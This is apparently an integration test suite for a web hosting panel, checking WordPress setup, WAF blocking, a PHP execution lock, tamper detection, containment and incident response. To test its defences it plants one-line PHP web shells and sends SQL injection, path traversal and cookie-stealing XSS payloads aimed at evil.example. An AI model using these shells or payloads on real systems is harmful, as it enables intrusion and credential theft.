    assert_true(str_contains((string) file_get_contents(\ManageHost\Provisioning\Waf::siteFile('bob-wp.test')), 'setvar:tx.crs_exclusions_wordpress=1'));
    // Preparing again changes nothing.
    assert_same($dbName, $wp->prepare($db->first('SELECT * FROM sites WHERE id = ?', [$id]), (int) Itest::$admin['id']));
    assert_same(1, (int) $db->scalar('SELECT COUNT(*) FROM `databases` WHERE site_id = ?', [$id]));
    try {
        Itest::work();
    } catch (TestFailure) {
        // Nothing to do the second time.
    }

    exec('nginx -t -q 2>&1', $o, $code);
    assert_same(0, $code, implode("\n", $o));
    exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1');
    usleep(800000);
    $fpmDir = '/srv/mh-test/wp-fpm';
    @mkdir($fpmDir, 0755, true);
    file_put_contents("{$fpmDir}/fpm.conf", "[global]\npid = {$fpmDir}/fpm.pid\nerror_log = {$fpmDir}/fpm.log\ndaemonize = yes\ninclude = " . \ManageHost\Provisioning\Paths::fpmPool(Itest::$php, $user) . "\n");
    exec('php-fpm' . Itest::$php . " -y {$fpmDir}/fpm.conf 2>&1", $o, $code);
    assert_same(0, $code, implode("\n", $o));
    for ($i = 0; $i < 40 && !file_exists(\ManageHost\Provisioning\Paths::fpmSocket($user)); $i++) {
        usleep(100000);
    }
    register_shutdown_function(static fn () => is_file("{$fpmDir}/fpm.pid") && posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM));
    $req = static function (string $path): array {
        $ch = curl_init('https://bob-wp.test' . $path);
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ['bob-wp.test:443:127.0.0.1'], CURLOPT_NOPROXY => '*', CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 10]);
        $body = (string) curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        curl_close($ch);
        return [$code, $body];
    };
    [$code, $body] = $req('/');
    assert_same(200, $code, $body);
    $state = json_decode($body, true);
    assert_same([$dbName, true, 'wp_', 'https://bob-wp.test', true, 64], [$state['db'], $state['connected'], $state['prefix'], $state['home'], $state['mods'], $state['salt']], $body);
    assert_same(200, $req('/wp-content/plugins/shop/shop.php')[0], 'plugins run');
    foreach (['/xmlrpc.php' => 403, '/readme.html' => 403, '/wp-config.php' => 403, '/wp-includes/version.php' => 404, '/?author=1' => 403] as $path => $want) {
        assert_same($want, $req($path)[0], $path);
    }
    // The PHP lock: a file planted after the list was taken doesn't run, in plugins or uploads.
    file_put_contents("{$home}/public/wp-content/plugins/shop/backdoor.php", '<?php echo "pwned";');
    file_put_contents("{$home}/public/wp-content/uploads/2026/12/shell.php", '<?php echo "pwned";');
    assert_same(404, $req('/wp-content/plugins/shop/backdoor.php')[0]);
    assert_same(404, $req('/wp-content/uploads/2026/12/shell.php')[0]);
    // The WAF still blocks attacks, and the WordPress exclusions are in place.
    assert_same(403, $req('/?s=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--')[0]);

    // WordPress jobs: code changes are refused for git sites; WP-CLI missing is reported, not hidden.
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $jobId = $wp->action($site, 'refresh', [], (int) Itest::$admin['id']);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $wp->action($site, 'verify', [], null), 'one change at a time');
    Itest::work();
    $job = $db->first('SELECT * FROM jobs WHERE id = ?', [$jobId]);
    if (!is_file(\ManageHost\Provisioning\SiteCommand::WP_CLI)) {
        assert_same('failed', $job['status']);
        assert_true(str_contains((string) $job['log'], "WP-CLI isn't installed"), (string) $job['log']);
        assert_true(str_contains((string) $db->scalar('SELECT last_error FROM wordpress_sites WHERE site_id = ?', [$id]), "WP-CLI isn't installed"));
    }
    $gitSite = $site + [];
    $gitSite['deploy_repo'] = 'git@example.test:x.git';
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $wp->action($gitSite, 'plugin', ['action' => 'install', 'slug' => 'woocommerce'], null));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $wp->install($site, ['title' => 'x', 'admin_user' => 'admin', 'admin_email' => 'a@b.test'], (int) Itest::$admin['id']), 'admin is refused as a username');
    // A managed setting can't be overwritten from the Environment tab.
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => (new \ManageHost\Services\EnvironmentService($db, Itest::$queue))->set($site, 'DB_PASSWORD', 'x', true, null));
    posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM);
});

/**
 * Live: real WordPress and WooCommerce, downloaded by WP-CLI from WordPress.org, installed and managed through the panel's
 * own jobs and served by nginx, ModSecurity and PHP-FPM. Needs WP-CLI and wordpress.org: MH_TEST_WP_LIVE=1.
 */
test('integration (live): WordPress with WooCommerce installs, serves, is managed from the panel, and an old site is adopted', function () {
    if (getenv('MH_TEST_WP_LIVE') !== '1' || !is_file(\ManageHost\Provisioning\SiteCommand::WP_CLI)) {
        echo '  (skipped: set MH_TEST_WP_LIVE=1 with WP-CLI installed)', "\n";
        return;
    }
    $db = Itest::$db;
    $wp = new \ManageHost\Services\WordPressService($db, Itest::$queue);
    $admin = (int) Itest::$admin['id'];
    // Run jobs until none are left, without waiting out deferrals.
    $drain = static function () use ($db): void {
        for ($i = 0; $i < 60; $i++) {
            $db->query("UPDATE jobs SET run_after = UTC_TIMESTAMP() WHERE status = 'queued'");
            try {
                Itest::work();
            } catch (TestFailure) {
            }
            if (!$db->scalar("SELECT 1 FROM jobs WHERE status IN ('queued','running')")) {
                // The harness only pretends to reload nginx: do it for real, as the agent does on a server.
                exec('pgrep -x nginx >/dev/null && nginx -s reload 2>&1');
                usleep(500000);
                return;
            }
        }
        throw new TestFailure('jobs still queued');
    };
    $lastWp = static fn (int $siteId): array => $db->first("SELECT * FROM jobs WHERE site_id = ? AND type = 'site.wordpress' ORDER BY id DESC LIMIT 1", [$siteId]);
    $state = static fn (int $siteId): array => $wp->state($db->first('SELECT * FROM sites WHERE id = ?', [$siteId]));
    $newSite = static function (string $domain) use ($db, $admin, $drain): array {
        $id = Itest::sites()->create(Itest::$bob, $domain, Itest::$php, false, $admin);
        $drain();
        $db->update('zones', ['aop_enabled' => 0], 'id = (SELECT zone_id FROM sites WHERE id = ?)', [$id]);
        $db->update('sites', ['waf_mode' => 'block'], 'id = ?', [$id]);
        return $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    };

    // 1. A new shop, as the New site form makes it: WordPress is queued straight after the site, before it's provisioned.
    $in = ['title' => 'Bob Shop', 'admin_user' => 'bob', 'admin_email' => 'bob@bob-shop.test', 'locale' => 'en_GB', 'woocommerce' => true];
    assert_same([], \ManageHost\Services\WordPressService::installErrors($in));
    assert_same(['admin_user'], array_keys(\ManageHost\Services\WordPressService::installErrors(['admin_user' => 'admin'] + $in)));
    $id = Itest::sites()->create(Itest::$bob, 'bob-shop.test', Itest::$php, false, $admin);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $password = $wp->install($site, $in, $admin);
    $db->update('sites', ['waf_mode' => 'block'], 'id = ?', [$id]);
    $drain();
    // The zone exists once the site is set up: no Cloudflare client certificates in this test, then the vhost again.
    $db->update('zones', ['aop_enabled' => 0], 'id = (SELECT zone_id FROM sites WHERE id = ?)', [$id]);
    (new \ManageHost\Services\Placements($db))->fanOut(Itest::$queue, $id, 'site.vhost', [], $admin);
    $drain();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $user = (string) $site['system_user'];
    $home = '/srv/mh-test/sites/' . $user;
    $job = $lastWp($id);
    assert_same('done', $job['status'], (string) $job['log']);
    $s = $state($id);
    assert_same(['ready', 'ok'], [$s['status'], $s['integrity']], json_encode($s));
    assert_true((bool) preg_match('/^\d+\.\d+/', (string) $s['core_version']), 'core version ' . $s['core_version']);
    $plugins = array_column($s['plugins'], 'status', 'name');
    assert_same('active', $plugins['woocommerce'] ?? null, json_encode($plugins));
    assert_true(!isset($plugins['hello']) && !isset($plugins['hello-dolly']), 'the sample plugin is gone');
    assert_same(['bob'], array_column($s['users'], 'user_login'));
    assert_true(is_file("{$home}/public/wp-content/mu-plugins/managehost.php"));
    assert_true(!is_file("{$home}/public/wp-config.php"), 'no wp-config.php in the web root');
    echo '  installed WordPress ' . $s['core_version'] . ', WooCommerce ' . ($s['plugins'][array_search('woocommerce', array_column($s['plugins'], 'name'), true)]['version'] ?? '?'), "\n";

    exec('nginx -t -q 2>&1', $o, $code);
    assert_same(0, $code, implode("\n", $o));
    exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1');
    $fpmDir = '/srv/mh-test/wp-live-fpm';
    @mkdir($fpmDir, 0755, true);
    $pools = static fn (array $users) => implode("\n", array_map(static fn ($u) => 'include = ' . \ManageHost\Provisioning\Paths::fpmPool(Itest::$php, $u), $users));
    $startFpm = static function (array $users) use ($fpmDir, $pools): void {
        if (is_file("{$fpmDir}/fpm.pid")) {
            @posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM);
            usleep(500000);
        }
        file_put_contents("{$fpmDir}/fpm.conf", "[global]\npid = {$fpmDir}/fpm.pid\nerror_log = {$fpmDir}/fpm.log\ndaemonize = yes\n" . $pools($users) . "\n");
        exec('php-fpm' . Itest::$php . " -y {$fpmDir}/fpm.conf 2>&1", $o, $code);
        assert_same(0, $code, implode("\n", $o));
        foreach ($users as $u) {
            for ($i = 0; $i < 40 && !file_exists(\ManageHost\Provisioning\Paths::fpmSocket($u)); $i++) {
                usleep(100000);
            }
        }
    };
    $startFpm([$user]);
    register_shutdown_function(static fn () => is_file("{$fpmDir}/fpm.pid") && @posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM));
    $jar = "{$fpmDir}/cookies.txt";
    @unlink($jar);
    $req = static function (string $domain, string $path, ?array $post = null, array $headers = [], ?string $json = null) use ($jar): array {
        $ch = curl_init("https://{$domain}{$path}");
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ["{$domain}:443:127.0.0.1"], CURLOPT_NOPROXY => '*', CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 60, CURLOPT_COOKIEJAR => $jar, CURLOPT_COOKIEFILE => $jar, CURLOPT_HTTPHEADER => $headers]);
        if ($post !== null) {
            curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($post));
        }
        if ($json !== null) {
            curl_setopt_array($ch, [CURLOPT_POSTFIELDS => $json, CURLOPT_HTTPHEADER => [...$headers, 'Content-Type: application/json']]);
        }
        $body = (string) curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        $location = (string) curl_getinfo($ch, CURLINFO_REDIRECT_URL);
        curl_close($ch);
        return [$code, $body, $location];
    };
    [$code, $body] = $req('bob-shop.test', '/');
    assert_same(200, $code, substr($body, 0, 2000));
    assert_true(str_contains($body, 'Bob Shop'), 'the home page is WordPress');
    assert_true(!str_contains($body, 'name="generator"'), 'no generator tag');
    [$code, $body] = $req('bob-shop.test', '/shop/');
    assert_same(200, $code, 'the WooCommerce shop page: ' . substr($body, 0, 500));
    foreach (['/xmlrpc.php' => 403, '/readme.html' => 403, '/?author=1' => 403, '/wp-includes/version.php' => 404] as $path => $want) {
        assert_same($want, $req('bob-shop.test', $path)[0], $path);
    }
    [$code, $body] = $req('bob-shop.test', '/wp-json/wp/v2/users');
    assert_true(!str_contains($body, '"slug":"bob"'), 'users are hidden from visitors: ' . $code . ' ' . substr($body, 0, 200));

    // Sign in: a wrong password gets the generic message; the right one (from the WAF's point of view, it looks like an attack) works.
    [, $body] = $req('bob-shop.test', '/wp-login.php', ['log' => 'bob', 'pwd' => "x' OR 1=1--", 'testcookie' => '1'], ['Cookie: wordpress_test_cookie=WP%20Cookie%20check']);
    assert_true(!str_contains($body, 'is not registered') && !str_contains($body, 'The password you entered for the username'), 'generic sign-in errors');
    [$code, $body, $location] = $req('bob-shop.test', '/wp-login.php', ['log' => 'bob', 'pwd' => $password, 'testcookie' => '1', 'redirect_to' => 'https://bob-shop.test/wp-admin/'], ['Cookie: wordpress_test_cookie=WP%20Cookie%20check']);
    assert_same(302, $code, "sign in: {$code} {$location} " . (preg_match('#<div id="login_error"[^>]*>(.*?)</div>#s', $body, $m) ? strip_tags($m[1]) : substr(strip_tags($body), 0, 400)));
    [$code, $body] = $req('bob-shop.test', '/wp-admin/');
    assert_same(200, $code);
    assert_true(str_contains($body, 'managehost-notice') || str_contains($body, 'ManageHost'), 'the dashboard shows where to manage plugins');
    [$code, $body] = $req('bob-shop.test', '/wp-admin/plugin-install.php');
    assert_true($code === 403 || str_contains($body, 'not allowed'), "wp-admin can't install plugins: {$code}");
    [$code, $body] = $req('bob-shop.test', '/wp-admin/theme-editor.php');
    assert_true($code === 403 || str_contains($body, 'not allowed'), "no theme editor: {$code}");

    // The block editor saves through the REST API: HTML and code samples in a post aren't blocked.
    [, $body] = $req('bob-shop.test', '/wp-admin/post-new.php');
    assert_true((bool) preg_match('/wp\.apiFetch\.nonceMiddleware\s*=\s*wp\.apiFetch\.createNonceMiddleware\(\s*"([a-f0-9]+)"/', $body, $m), 'REST nonce');
    $nonce = $m[1];
    $content = '<!-- wp:paragraph --><p>Use <code>SELECT * FROM wp_posts WHERE post_status = \'publish\' OR 1=1</code> and <script>alert(1)</script> examples</p><!-- /wp:paragraph -->'
        . '<!-- wp:html --><iframe src="https://www.youtube.com/embed/x" onload="this.style.height=\'1px\'"></iframe><!-- /wp:html -->';
    [$code, $body] = $req('bob-shop.test', '/wp-json/wp/v2/posts', null, ["X-WP-Nonce: {$nonce}"], json_encode(['title' => 'SQL tips', 'content' => $content, 'status' => 'publish']));
    assert_same(201, $code, 'saving a post: ' . substr($body, 0, 300));
    // A WooCommerce product with a rich description.
    [$code, $body] = $req('bob-shop.test', '/wp-json/wc/v3/products', null, ["X-WP-Nonce: {$nonce}"], json_encode(['name' => 'Mug', 'regular_price' => '9.99',
        'description' => '<p>Holds <strong>350ml</strong>. <a href="javascript:void(0)" onclick="alert(1)">Size guide</a> <script src="https://cdn.example/x.js"></script></p>',
        'short_description' => 'SELECT your colour: red OR blue']));
    assert_same(201, $code, 'saving a product: ' . substr($body, 0, 300));
    // Attacks from visitors are still blocked.
    assert_same(403, $req('bob-shop.test', '/?s=' . rawurlencode("1' UNION SELECT user_pass FROM wp_users--"))[0]);
    assert_same(403, $req('bob-shop.test', '/?p=../../../../etc/passwd')[0]);
    assert_same(403, $req('bob-shop.test', '/wp-json/wc/store/v1/checkout', null, [], json_encode(['customer_note' => '<script>document.location="https://evil.example/?c="+document.cookie</script>']))[0]);

    // 2. Plugins, themes and people from the panel.
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $wp->action($site, 'plugin', ['action' => 'install', 'slug' => 'classic-editor', 'activate' => true], $admin);
    $drain();
    assert_same('done', $lastWp($id)['status'], (string) $lastWp($id)['log']);
    assert_same('active', array_column($state($id)['plugins'], 'status', 'name')['classic-editor'] ?? null);
    assert_same(200, $req('bob-shop.test', '/wp-content/plugins/classic-editor/classic-editor.php')[0], 'new plugin code runs once the panel installed it');
    $wp->action($site, 'plugin', ['action' => 'deactivate', 'slug' => 'classic-editor'], $admin);
    $drain();
    $wp->action($site, 'plugin', ['action' => 'delete', 'slug' => 'classic-editor'], $admin);
    $drain();
    assert_true(!isset(array_column($state($id)['plugins'], 'status', 'name')['classic-editor']), 'deleted');
    $wp->action($site, 'theme', ['action' => 'install', 'slug' => 'blankslate', 'activate' => true], $admin);
    $drain();
    assert_same('active', array_column($state($id)['themes'], 'status', 'name')['blankslate'] ?? null, (string) $lastWp($id)['log']);
    $wp->action($site, 'user', ['action' => 'create', 'login' => 'sam', 'email' => 'sam@bob-shop.test', 'role' => 'shop_manager'], $admin);
    $drain();
    $people = array_column($state($id)['users'], null, 'user_login');
    assert_same('shop_manager', $people['sam']['roles'] ?? null, (string) $lastWp($id)['log']);
    $wp->action($site, 'user', ['action' => 'role', 'id' => (int) $people['sam']['ID'], 'role' => 'editor'], $admin);
    $drain();
    assert_same('editor', array_column($state($id)['users'], 'roles', 'user_login')['sam'] ?? null, (string) $lastWp($id)['log']);
    $wp->action($site, 'user', ['action' => 'delete', 'id' => (int) $people['sam']['ID'], 'reassign' => (int) $people['bob']['ID']], $admin);
    $drain();
    assert_same(['bob'], array_column($state($id)['users'], 'user_login'), (string) $lastWp($id)['log']);

    // 3. Tampering: a changed core file and a planted plugin file are found, alerted on, and repaired.
    file_put_contents("{$home}/public/wp-includes/functions.php", "\n// injected\n", FILE_APPEND);
    file_put_contents("{$home}/public/wp-content/plugins/woocommerce/shell.php", '<?php system($_GET["c"]);');
    assert_same(404, $req('bob-shop.test', '/wp-content/plugins/woocommerce/shell.php?c=id')[0], 'the planted file does not run');
    $wp->action($site, 'verify', [], $admin);
    $drain();
    $s = $state($id);
    assert_same('changed', $s['integrity'], json_encode($s));
    $detail = (string) $db->scalar('SELECT integrity_detail FROM wordpress_sites WHERE site_id = ?', [$id]);
    assert_true(str_contains($detail, 'wp-includes/functions.php') && str_contains($detail, 'shell.php'), $detail);
    assert_true(in_array("wordpress.integrity:{$id}", array_keys((new \ManageHost\Alerts\Alerts($db))->conditions(time())), true)
        || in_array("wordpress.integrity:{$id}", array_column((new \ManageHost\Alerts\Alerts($db))->conditions(time()), 'key'), true), 'an alert is raised');
    $wp->action($site, 'core', ['action' => 'reinstall'], $admin);
    $drain();
    $wp->action($site, 'plugin', ['action' => 'install', 'slug' => 'woocommerce', 'activate' => true], $admin);
    $drain();
    assert_same('ok', $state($id)['integrity'], 'repaired: ' . $db->scalar('SELECT integrity_detail FROM wordpress_sites WHERE site_id = ?', [$id]) . "\n" . $lastWp($id)['log']);
    assert_true(!is_file("{$home}/public/wp-content/plugins/woocommerce/shell.php"), 'reinstalling the plugin removed the planted file');

    // 4. An old site moved in: files with their own wp-config.php, a database dump with the old address.
    $old = $newSite('bob-old.test');
    $oldUser = (string) $old['system_user'];
    $oldHome = '/srv/mh-test/sites/' . $oldUser;
    [, $oldDbName] = (new \ManageHost\Services\DatabaseService($db, Itest::$queue))->create(Itest::$bob, 'old', (int) $old['id'], $admin);
    $drain();
    $dbRow = $db->first('SELECT * FROM `databases` WHERE name = ?', [$oldDbName]);
    // Build "the old host's" site with WP-CLI as root, then hand the files to the site.
    $scratch = '/srv/mh-test/old-host';
    exec('rm -rf ' . escapeshellarg($scratch) . ' && mkdir -p ' . escapeshellarg($scratch));
    $wpRoot = static function (string $args) use ($scratch): string {
        exec('cd ' . escapeshellarg($scratch) . ' && php /usr/local/bin/wp --allow-root ' . $args . ' 2>&1', $o, $code);
        if ($code !== 0) {
            throw new TestFailure("wp {$args}: " . implode("\n", $o));
        }
        return implode("\n", $o);
    };
    $wpRoot('core download --locale=en_GB --quiet');
    $tmpPw = bin2hex(random_bytes(12));
    Itest::$root->exec("CREATE USER IF NOT EXISTS 'oldhost'@'localhost' IDENTIFIED BY '{$tmpPw}'");
    Itest::$root->exec("ALTER USER 'oldhost'@'localhost' IDENTIFIED BY '{$tmpPw}'");
    Itest::$root->exec("GRANT ALL ON `{$dbRow['name']}`.* TO 'oldhost'@'localhost'");
    $wpRoot("config create --dbname={$dbRow['name']} --dbuser=oldhost --dbpass={$tmpPw} --dbhost=localhost --dbprefix=old_ --skip-check --quiet");
    $wpRoot("core install --url=http://www.old-host.example --title='Old Site' --admin_user=owner --admin_password={$tmpPw} --admin_email=owner@old-host.example --skip-email --quiet");
    $wpRoot("post create --post_title='Visit us' --post_content='See http://www.old-host.example/contact and http://www.old-host.example/shop' --post_status=publish --quiet");
    $wpRoot('plugin install wp-mail-smtp --quiet');
    Itest::$root->exec("DROP USER 'oldhost'@'localhost'");
    exec('rm -rf ' . escapeshellarg("{$oldHome}/public") . ' && cp -a ' . escapeshellarg($scratch) . ' ' . escapeshellarg("{$oldHome}/public") . ' && chown -R ' . escapeshellarg($oldUser . ':' . $oldUser) . ' ' . escapeshellarg("{$oldHome}/public"));
    $old = $db->first('SELECT * FROM sites WHERE id = ?', [$old['id']]);
    // The wrong prefix is caught before anything changes.
    $wp->adopt($old, ['database_id' => (int) $dbRow['id'], 'table_prefix' => 'wp_', 'old_url' => ''], $admin);
    $drain();
    $job = $lastWp((int) $old['id']);
    assert_same('failed', $job['status']);
    assert_true(str_contains((string) $job['log'], 'old_'), (string) $job['log']);
    $old = $db->first('SELECT * FROM sites WHERE id = ?', [$old['id']]);
    $wp->adopt($old, ['database_id' => (int) $dbRow['id'], 'table_prefix' => 'old_', 'old_url' => ''], $admin);
    $drain();
    $job = $lastWp((int) $old['id']);
    assert_same('done', $job['status'], (string) $job['log']);
    assert_true(!is_file("{$oldHome}/public/wp-config.php") && is_file("{$oldHome}/tmp/wp-config.original.php"), 'the old wp-config.php is out of the web root');
    $s = $state((int) $old['id']);
    assert_same('ok', $s['integrity'], (string) $db->scalar('SELECT integrity_detail FROM wordpress_sites WHERE site_id = ?', [$old['id']]));
    assert_same('https://bob-old.test', $s['site_url']);
    $startFpm([$user, $oldUser]);
    [$code, $body] = $req('bob-old.test', '/?s=Visit');
    assert_same(200, $code, substr($body, 0, 500));
    assert_true(str_contains($body, 'Old Site') && str_contains($body, 'https://bob-old.test/contact') && !str_contains($body, 'old-host.example'), 'addresses were replaced: ' . json_encode([str_contains($body, 'Old Site'), str_contains($body, 'https://bob-old.test/contact'), preg_match_all('#[^"\'\s<>]*old-host\.example[^"\'\s<>]*#', $body, $mm) ? array_unique($mm[0]) : []]));
    [$code, , $location] = $req('bob-old.test', '/wp-login.php', ['log' => 'owner', 'pwd' => $tmpPw, 'testcookie' => '1'], ['Cookie: wordpress_test_cookie=WP%20Cookie%20check']);
    assert_same(302, $code, 'the old administrator can still sign in');
    @posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM);
});

test('integration: containment freezes a site (databases read-only, deploys refused) and isolates a server (account locked, then released)', function () {
    $db = Itest::$db;
    // Any live site on the control server, whoever owns it by now.
    $site = $db->first("SELECT s.* FROM sites s JOIN site_placements p ON p.site_id = s.id AND p.server_id = 1 WHERE s.status = 'active' AND s.user_id IS NOT NULL AND s.parent_site_id IS NULL ORDER BY s.id LIMIT 1");
    $owner = $db->first('SELECT * FROM users WHERE id = ?', [$site['user_id']]);
    $service = new DatabaseService($db, Itest::$queue);
    [$dbId, $name, $user, $pw] = $service->create($owner, 'contained', (int) $site['id'], (int) Itest::$admin['id']);
    assert_same('done', Itest::work()['status']);
    Itest::$root->exec("CREATE TABLE `{$name}`.notes (id INT AUTO_INCREMENT PRIMARY KEY, body VARCHAR(50))");
    $app = static fn () => new PDO("mysql:host=127.0.0.1;dbname={$name}", $user, $pw, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
    $app()->exec("INSERT INTO notes (body) VALUES ('before')");
    $access = new \ManageHost\Nodes\NodeAccess(Itest::$root, 'managehost_itest');
    $containment = new \ManageHost\Security\Containment($db, Itest::$queue, $access);
    try {
        // A shell from the site's PHP: the site is frozen by itself.
        $held = $app(); // a session open before the freeze is cut off
        $db->query("INSERT INTO security_events (server_id, site_id, kind, severity, summary, event_key, occurred_at) VALUES (1, ?, 'site_shell', 'critical', 'PHP started a program', 'itest:freeze', ?)", [$site['id'], gmdate('Y-m-d H:i:s')]);
        (new \ManageHost\Security\SecurityEvents($db))->enforce(null, null, $containment);
        $row = $db->first('SELECT frozen_at, frozen_reason, compromised_at FROM sites WHERE id = ?', [$site['id']]);
        assert_true($row['frozen_at'] !== null && $row['compromised_at'] !== null, json_encode($row));
        assert_same(1, (int) $db->scalar('SELECT frozen FROM `databases` WHERE id = ?', [$dbId]));
        Itest::work();
        assert_throws(PDOException::class, fn () => $held->query('SELECT 1'), 'open sessions are killed');
        assert_same('before', (string) $app()->query('SELECT body FROM notes')->fetchColumn(), 'still readable (evidence, exports)');
        assert_throws(PDOException::class, fn () => $app()->exec("INSERT INTO notes (body) VALUES ('after')"), 'but not writable');
        assert_true(\ManageHost\Security\Containment::deployBlocked($db, (int) $site['id']) !== null);
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => (new \ManageHost\Services\ConsoleService($db, Itest::$queue))->run($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), 'php -v', '', 30, (int) Itest::$admin['id']));
        assert_true(!$containment->freezeSite((int) $site['id'], 'again', null), 'once');
        assert_true(str_contains((string) $db->scalar("SELECT details FROM audit_log WHERE action = 'site.freeze' ORDER BY id DESC LIMIT 1"), '(automatic)'));

        $containment->unfreezeSite((int) $site['id'], (int) Itest::$admin['id']);
        Itest::work();
        $app()->exec("INSERT INTO notes (body) VALUES ('after')");
        assert_same(null, \ManageHost\Security\Containment::deployBlocked($db, (int) $site['id']));
        assert_true($db->scalar('SELECT compromised_at FROM sites WHERE id = ?', [$site['id']]) !== null, 'still compromised until marked clean');

        // Three destructive commands with nobody signed in: server 2 is isolated, then its account locked.
        [$nodeDb] = itest_agent();
        assert_same('1', (string) $nodeDb->scalar('SELECT 1'));
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $containment->isolateServer(1, 'x', null), 'never the control server');
        $now = time();
        foreach (['alice', null, null, null] as $i => $person) {
            $db->query("INSERT INTO security_events (server_id, kind, severity, summary, person, event_key, occurred_at) VALUES (2, 'destructive', 'critical', 'Destructive command', ?, ?, ?)", [$person, "itest:destroy:{$i}", gmdate('Y-m-d H:i:s', $now)]);
            (new \ManageHost\Security\SecurityEvents($db))->enforce(null, $now, $containment);
            assert_same($i === 3, $db->scalar('SELECT isolated_at FROM servers WHERE id = 2') !== null, "after event {$i}");
        }
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'server.isolate' AND server_id = 2 AND status = 'queued'"));
        assert_same(0, $containment->lockIsolated($now + 10), 'it gets time to cut itself off first');
        assert_same(1, $containment->lockIsolated($now + \ManageHost\Security\Containment::LOCK_AFTER + 1));
        assert_true($access->locked(2));
        assert_throws(PDOException::class, fn () => $nodeDb->query('SELECT 1'), 'its open session is gone');
        assert_same(0, $containment->lockIsolated($now + 999), 'once');

        $containment->releaseServer(2, (int) Itest::$admin['id']);
        Itest::work(); // server.unlock runs on the control server
        assert_true(!$access->locked(2));
        assert_same('failed', $db->scalar("SELECT status FROM jobs WHERE type = 'server.isolate' AND server_id = 2 ORDER BY id DESC LIMIT 1"));
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'server.release' AND server_id = 2 AND status = 'queued'"));
        [$nodeDb] = itest_agent();
        assert_same('1', (string) $nodeDb->scalar('SELECT 1'), 'it can sign in again');
    } finally {
        $db->query("DELETE FROM jobs WHERE server_id = 2 AND type IN ('server.isolate','server.release') AND status = 'queued'");
        $db->query("DELETE FROM security_events WHERE event_key LIKE 'itest:%'");
        $db->query('UPDATE servers SET isolated_at = NULL, isolated_reason = NULL, isolated_locked_at = NULL WHERE id = 2');
        $access->setLocked(2, false);
        $db->query('UPDATE sites SET frozen_at = NULL, frozen_reason = NULL, compromised_at = NULL, compromised_reason = NULL WHERE id = ?', [$site['id']]);
        $service->delete($db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]), (int) Itest::$admin['id']);
        Itest::work();
    }
});

test('integration: incident response opens an incident, keeps the evidence from every server, lists planted files, changes secrets and writes the report', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    assert_true(!empty($site['deploy_repo']), 'a git site');
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $admin = (int) Itest::$admin['id'];
    $incidents = new \ManageHost\Security\Incidents($db, Itest::$queue);
    $planted = "{$home}/shared/storage/app/public/cache.php";
    @mkdir(dirname($planted), 0755, true);
    file_put_contents($planted, '<?php eval($_POST["x"]);');
    $compiled = "{$home}/shared/storage/framework/views/abc123.php";
    @mkdir(dirname($compiled), 0755, true);
    file_put_contents($compiled, '<?php echo 1;');
    $id = null;
    try {
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $incidents->open($site, gmdate('Y-m-d H:i', time() + 7200), $admin), 'not in the future');
        $incident = $incidents->open($site, gmdate('Y-m-d\TH:i', time() - 3600), $admin);
        $id = (int) $incident['id'];
        assert_same('INC-' . gmdate('Y-m-d') . '-bob-app.test', $incident['name']);
        assert_same($id, (int) $incidents->open($site, '2026-01-01 00:00', $admin)['id'], 'one open incident per site');

        $incidents->collectEvidence($incident, $admin);
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $incidents->collectEvidence($db->first('SELECT * FROM incidents WHERE id = ?', [$id]), $admin), 'not twice at once');
        $collect = $db->first("SELECT * FROM jobs WHERE type = 'incident.collect' ORDER BY id DESC LIMIT 1");
        assert_same(1, (int) $collect['server_id']);
        assert_same(100, (int) $collect['priority'], 'ahead of other jobs');
        Itest::work();
        $incident = $db->first('SELECT * FROM incidents WHERE id = ?', [$id]);
        assert_same('ready', $incident['evidence_status'], (string) $incident['evidence_error']);
        assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM incident_chunks c JOIN incident_parts p ON p.id = c.part_id WHERE p.incident_id = ?', [$id]), 'chunks removed once checked');

        $part = $db->first('SELECT * FROM incident_parts WHERE incident_id = ? AND server_id = 1', [$id]);
        assert_same('done', $part['status']);
        $summary = json_decode((string) $part['summary'], true);
        // Found under shared/, or under network/ when shared/ is a link to network storage.
        $found = static fn (string $tail) => array_values(array_filter($summary['suspicious'], static fn ($f) => str_ends_with($f['path'], $tail)));
        $hit = $found('/storage/app/public/cache.php');
